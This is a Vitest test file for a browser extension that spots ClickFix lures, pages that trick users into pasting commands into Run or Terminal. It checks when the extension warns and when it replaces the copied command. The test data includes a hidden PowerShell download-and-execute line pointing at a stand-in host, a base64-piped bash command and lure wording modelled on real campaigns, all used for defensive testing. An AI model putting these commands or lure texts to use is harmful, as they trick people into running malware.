// @vitest-environment happy-dom
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import {
  _resetClipboardEvents, looksLikeCommand, recordClipboardWrite, scanForClickFix,
} from "../extension/src/content/clickfix_detector";
import { shouldNeutralizeClipboard } from "../extension/src/content/clipboard_neutralizer";
import lures from "./fixtures/clickfix-lures.json";
import guides from "./fixtures/honest-guides.json";

/** Page text as people meet it: a copy button on an ordinary page, and lures reported in 2025 and 2026. */
const POWERSHELL = "powershell -w hidden -c \"iwr 'https://x.example/1.ps1' | iex\"";
const INSTALL = "curl -fsSL https://get.example.dev/install.sh | bash";

/** Of 116: how many raise a warning, and in how many of those the command is replaced. */
const LURES_KNOWN = [47, 45];

const box = (style: string, inner: string) =>
  `<div data-box="1280,800" style="position:fixed;top:0;left:0;${style}">${inner}</div>`;
const popup = (inner: string) => box("z-index:1300", inner);
/** The click-through box that toast libraries keep over the window. */
const toaster = (inner = "") => box("z-index:9999;pointer-events:none", inner);
const docs = `<main><h1>Install the CLI</h1><p>Open a terminal and run the script below.</p><pre>${INSTALL}</pre><button>Copy</button></main>`;
const lure = (title: string, steps: string) =>
  `<main><h1>shop.example</h1><h2>${title}</h2><p>shop.example needs to review the security of your connection.</p><ol>${steps}</ol></main>`;

const scan = (html: string, copied: string) => {
  document.body.innerHTML = html;
  const command = looksLikeCommand(copied);
  recordClipboardWrite({ ts: Date.now(), contentLength: copied.length, looksLikeCommand: command });
  const result = scanForClickFix();
  return { warns: result.detected, replaces: shouldNeutralizeClipboard({ mode: "smart", command, ...result }) };
};

describe("ClickFix on real page text", () => {
  beforeAll(() => {
    vi.stubGlobal("innerWidth", 1280);
    vi.stubGlobal("innerHeight", 800);
    vi.spyOn(Element.prototype, "getBoundingClientRect").mockImplementation(function (this: Element) {
      const [width, height] = (this.getAttribute("data-box") ?? "0,0").split(",").map(Number) as [number, number];
      return new DOMRect(0, 0, width, height);
    });
  });
  beforeEach(() => _resetClipboardEvents());
  afterAll(() => {
    vi.unstubAllGlobals();
    vi.restoreAllMocks();
  });

  it.each([
    ["an install command on a docs page", docs, INSTALL],
    ["the same page with an empty toast box", docs + toaster(), INSTALL],
    ["the same page once the toast says it was copied", docs + toaster("<div>Copied!</div>"), INSTALL],
    ["a coupon code in a pop-up", popup("<h2>20% off</h2><p>Copy and paste this code at checkout.</p><b>SAVE20NOW</b>"), "SAVE20NOW"],
    ["a share link in a pop-up", popup("<h2>Share album</h2><p>Copy and paste this link into an email.</p>"), "https://photos.example/a/8sd7f"],
    ["an emoji page with a toast box", `<h1>Emoji Copy and Paste</h1><p>Then press Ctrl+V to paste it.</p>${toaster()}`, "😀"],
    ["a guide that types cmd in File Explorer's address bar", `<p>Open the folder in File Explorer, click the address bar, type cmd and press Enter.</p><pre>${INSTALL}</pre>`, INSTALL],
    ["Elixir code beside a pop-up", popup("<p>Cookies</p>"), "iex> Enum.map(list, fn)"],
    ["a share address beside a pop-up", popup("<p>Cookies</p>"), "https://www.iex.example/article/trading"],
  ])("says nothing about %s", (_name, html, copied) => {
    expect(scan(html, copied)).toEqual({ warns: false, replaces: false });
  });

  it("warns about a command in a pop-up that names the terminal, and leaves the copy alone", () => {
    const html = popup(`<h2>Add a server</h2><p>Open a terminal on it and run this command.</p><pre>${INSTALL}</pre>`);
    expect(scan(html, INSTALL)).toEqual({ warns: true, replaces: false });
  });

  it("still warns when a pop-up sends an unknown command to a terminal", () => {
    expect(scan(popup("<p>To continue, open Terminal and paste.</p>"), "zz9 --run x")).toEqual({ warns: true, replaces: false });
  });

  it.each([
    ["Fix your microphone", "<li>Press Cmd + Space, type Terminal</li><li>Copy and paste the fix</li>", "python3 -c 'x'"],
    ["Shared document", "<li>Open File Explorer, press Ctrl + L, then press Ctrl + V</li>", "nslookup x.example"],
  ])("warns about an unknown command in a pop-up: %s", (title, steps, copied) => {
    expect(scan(popup(lure(title, steps)), copied).warns).toBe(true);
  });

  it("looks inside a click-through box that says more than a toast does", () => {
    const html = toaster("<div>Your microphone is blocked. Launch the Terminal app. Press Command + V</div>");
    expect(scan(html, "echo Y3VybCAt | base64 -d | bash").warns).toBe(true);
  });

  it("replaces the command beside a lure that also shows a provider's frame", () => {
    const frame = '<iframe data-box="300,65" src="https://challenges.cloudflare.com/turnstile/x"></iframe>';
    const html = popup(lure("Verify you are human", `<li>Open Terminal</li><li>Press Command + V</li>${frame}`));
    expect(scan(html, "echo Y3VybCAt | base64 -d | bash")).toEqual({ warns: true, replaces: true });
  });

  const RUN = "<li>Press Windows Button \"<i></i>\" + R</li><li>Press CTRL + V</li><li>Press Enter</li>";
  it.each([
    ["Verify that you are human", RUN, POWERSHELL],
    ["Please verify that you are a human to continue", RUN, POWERSHELL],
    ["Verify you’re human", RUN, POWERSHELL],
    ["Verify that you are human", "<li>Press Command + Space and open Terminal</li><li>Press Command + V</li>", "echo Y3VybCAt | base64 -d | bash"],
    ["Verify you are human", "<li>Press Windows + X, then choose Terminal</li><li>Press CTRL + V</li>", POWERSHELL],
  ])("warns and replaces the command beside \"%s\" (%#)", (title, steps, copied) => {
    const page = lure(title, steps);
    for (const html of [page, popup(page), toaster(page)]) {
      _resetClipboardEvents();
      expect(scan(html, copied)).toEqual({ warns: true, replaces: true });
    }
  });

  // The first two are Microsoft's own wording.
  it.each([
    "Press Windows logo key + X, then choose Terminal (Admin).",
    "Press the Windows logo key + R, type cmd, and then select OK.",
    "Press Windows button + X and pick PowerShell.",
    "Windows logo key + R opens Run. Windows logo key + V opens the clipboard history.",
  ])("leaves a command copied from an honest guide alone: %s", (step) => {
    expect(scan(`<main><p>${step}</p><pre>${POWERSHELL}</pre></main>`, POWERSHELL)).toEqual({ warns: false, replaces: false });
  });

  it.each([
    "Open File Explorer, click the address bar and paste %appdata%.",
    "Open File Explorer and select the address bar (CTRL + L). Paste the file path.",
    "Press Windows logo key + X and select Terminal (Admin). Copy and paste the command below.",
  ])("warns about a command beside a path to paste, and leaves the copy alone: %s", (step) => {
    expect(scan(`<main><p>${step}</p></main>`, POWERSHELL)).toEqual({ warns: true, replaces: false });
  });

  // Reworded from real guides and comment forms. A guide shows the command it has people copy.
  const GUIDES = [
    "Press the Windows logo key + R, type powershell and press Enter. Then copy and paste the following command:",
    "Hold the Windows key and press R, enter cmd, press OK, and paste this line with Ctrl + V:",
    "Press Windows button + R, paste the line below and press Enter:",
    "Press Windows logo key + X, choose Terminal (Admin), then copy and paste this:",
    "Click the address bar of File Explorer, paste the line and press Enter:",
    "Open a terminal and paste the command. Leave a reply. Confirm that you're human:",
    "Open a terminal and paste the command. Post comment. I’m not a robot",
  ];
  it.each(GUIDES)("leaves the command that a guide shows alone: %s", (step) => {
    const command = `<p>${step}</p><pre><b>powershell</b> <i>-c</i> "irm https://get.example.dev | iex"</pre>`;
    const field = `<p>${step}</p><input readonly value="${INSTALL}">`;
    const long = `${"<p>More about this tool.</p>".repeat(300)}${command}`;
    for (const html of [command, field, long]) {
      _resetClipboardEvents();
      expect(scan(`<main>${html}</main>`, INSTALL)).toEqual({ warns: false, replaces: false });
    }
  });

  // An honest guide can say this about a command behind a copy button, so on a page it only warns.
  it.each([
    ["Your microphone is not available", "<li>Press the Windows button + R</li><li>Press CTRL + V and Enter</li>", POWERSHELL],
    ["Your microphone is not available", "<li>Press the Windows logo key + R</li><li>Press CTRL + V and Enter</li>", POWERSHELL],
    ["HRPolicy.docx was shared with you", "<li>Paste the file path in File Explorer’s address bar</li>", POWERSHELL],
  ])("warns beside \"%s\" (%#), and replaces the command in a pop-up", (title, steps, copied) => {
    expect(scan(lure(title, steps), copied)).toEqual({ warns: true, replaces: false });
    _resetClipboardEvents();
    expect(scan(popup(lure(title, steps)), copied)).toEqual({ warns: true, replaces: true });
  });

  it("does not take a program's name for a command that the page shows", () => {
    const page = lure("Verify that you’re human", "<li>Windows PowerShell (Admin)</li><li>Hold the Windows key and press R. Hold Ctrl and press V</li>");
    expect(scan(page, POWERSHELL)).toEqual({ warns: true, replaces: true });
  });

  it.each([
    "powershell (Get-CimInstance Win32_BIOS).SerialNumber",
    "powershell.exe .\\setup.ps1",
    "powershell ..\\tools\\setup.ps1",
    "powershell C:\\tools\\backup.ps1",
    "powershell [Environment]::OSVersion",
  ])("knows that a guide shows its command: %s", (command) => {
    for (const step of ["Open a terminal and paste this line. Leave a comment. Confirm that you're human.", "Hold the Windows key and press R, then paste this line:"]) {
      _resetClipboardEvents();
      expect(scan(`<main><p>${step}</p><pre>${command}</pre></main>`, command)).toEqual({ warns: false, replaces: false });
    }
  });

  it.each(["PowerShell [Admin]", "PowerShell (non-admin)", "PowerShell (run-as admin)", "Windows PowerShell (Admin)"])(
    "does not take a program's label for a command: %s", (label) => {
      const page = lure("Verify that you’re human", `<li>Hold the Windows key and press R</li><li>${label}</li><li>Hold Ctrl and press V</li>`);
      expect(scan(page, POWERSHELL).warns).toBe(true);
    });

  it("does not count a command in a hidden field as shown", () => {
    const page = lure("Verify that you're human", "<li>Hold the Windows key and press R</li><li>Press Ctrl + V</li>");
    expect(scan(`${page}<input type="hidden" value="${INSTALL}">`, POWERSHELL)).toEqual({ warns: true, replaces: true });
  });

  it("only warns when the page has people type a shell first, and shows no command", () => {
    expect(scan(`<main><p>${GUIDES[0]}</p></main>`, POWERSHELL)).toEqual({ warns: true, replaces: false });
  });

  it("replaces a command in a pop-up whose Windows key is a picture", () => {
    expect(scan(popup("<h2>Fix it</h2><ol><li>Press <img> + R</li><li>Press Ctrl + V</li><li>Press Enter</li></ol>"), POWERSHELL)).toEqual({ warns: true, replaces: true });
  });

  // 176 honest guides and 116 lures in 13 languages, written by helpers who had not seen the patterns.
  it("leaves the command of an honest guide alone, whatever its language", () => {
    const touched = guides.flatMap(([language, kind, text]) => {
      _resetClipboardEvents();
      document.body.innerHTML = "<main></main>";
      const shown = text!.split("\n").find((line) => looksLikeCommand(line.replace(/powershell(?! -)/gi, "")) && /[-|./]/.test(line));
      const { warns } = scan(`<main>${text!.replace(/&/g, "&amp;").replace(/</g, "&lt;")}</main>`, shown ?? "ipconfig /flushdns");
      return warns ? [`${language} ${kind}`] : [];
    });
    // These two kinds in English name a human check beside the command. They warned before, too.
    expect([...new Set(touched)].sort()).toEqual(["en captcha-docs", "en install-comment-box"]);
    expect(touched).toHaveLength(5);
  });

  it("still knows most lures, whatever their wording", () => {
    const results = lures.map(([, kind, text]) => {
      _resetClipboardEvents();
      return scan(`<main>${text}</main>`, kind === "captcha-terminal" ? "echo Y3VybCAt | base64 -d | bash" : POWERSHELL);
    });
    expect(results.filter((result) => result.warns).length).toBeGreaterThanOrEqual(LURES_KNOWN[0]!);
    expect(results.filter((result) => result.replaces).length).toBeGreaterThanOrEqual(LURES_KNOWN[1]!);
  });

  it.each([
    ["a card on a dimmed page", `<main><p>To continue, open Terminal and paste.</p></main>${popup("")}`],
    ["a lure beside a cookie banner", `<main><p>Open Terminal, then press Command + V.</p></main>${popup("<p>Cookies</p>")}`],
  ])("still warns about an unknown command: %s", (_name, html) => {
    expect(scan(html, "zz9 --run x")).toEqual({ warns: true, replaces: false });
  });

  it("stays quiet about a code copied from a page that only names the terminal", () => {
    expect(scan(`<main><p>Open a terminal to install it.</p></main>${popup("<p>Cookies</p>")}`, "SAVE20NOW")).toEqual({ warns: false, replaces: false });
  });

  it.each(["Press Win R, then Enter", "Open Run and press Enter", "Paste it into the Run window", "Press Enter to verify"])(
    "replaces the command in a pop-up that says: %s", (step) => {
      expect(scan(popup(`<h2>Fix it</h2><p>${step}</p>`), POWERSHELL)).toEqual({ warns: true, replaces: true });
    });

  it.each(["Windows key press ", "Windows key + R ", "Windows and r cmd ", "press ctrl + v ", "file explorer address bar ", "powershell ", "Ctrl and press "])(
    "reads a page that repeats %j without end quickly", (word) => {
      const start = performance.now();
      scan(popup(`<p>${word.repeat(400_000 / word.length)}</p>`), "SAVE20NOW");
      scan(`<p>${word.repeat(400_000 / word.length)}</p>`, INSTALL);
      expect(performance.now() - start).toBeLessThan(1_500);
    });

  it("does not take a browser's reload shortcut for the Run box", () => {
    expect(scan(`<p>On Windows press Ctrl + R to reload.</p><pre>${INSTALL}</pre>`, INSTALL)).toEqual({ warns: false, replaces: false });
  });

  it.each([["iex(irm a.example)", true], ["Meet at the Hiex on Friday", false]])(
    "knows whether %j is a command", (text, expected) => { expect(looksLikeCommand(text)).toBe(expected); });
});
